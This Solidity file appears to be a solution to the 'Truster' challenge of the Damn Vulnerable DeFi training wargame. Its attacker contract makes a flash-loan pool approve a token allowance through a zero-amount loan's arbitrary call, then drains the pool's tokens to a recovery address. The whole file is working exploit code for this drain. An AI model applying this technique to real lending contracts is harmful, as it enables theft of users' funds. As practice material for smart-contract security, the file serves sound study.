// SPDX-License-Identifier: MIT
pragma solidity =0.8.25;

import {TrusterLenderPool} from "../src/TrusterLenderPool.sol";
import {DamnValuableToken} from "damn-vulnerable-defi-contracts/DamnValuableToken.sol";

contract TrusterAttacker {
    constructor(TrusterLenderPool pool, DamnValuableToken token, address recovery, uint256 amount) {
        // Step 2: Generate payload for subsequent sending.
        // The payload approves this attacker contract to spend
        // the pool's tokens. The pool is the approver, so the
        // approval is granted from the pool's own context.
        bytes memory payload = abi.encodeCall(token.approve, (address(this), amount));

        // Step 3: TrusterAttacker invokes a flash loan from the pool,
        // attaching a prepared payload. Since the goal is to deliver
        // the payload, the loan amount is zero.
        pool.flashLoan(0, address(this), address(token), payload);

        // Step 4: TrusterAttacker checks whether it has received allowance
        // to move the pool's tokens, and if successful, sends the pool
        // tokens directly to recovery.
        require(token.allowance(address(pool), address(this)) >= amount, "Not enough allowance");
        token.transferFrom(address(pool), recovery, amount);
    }   
}
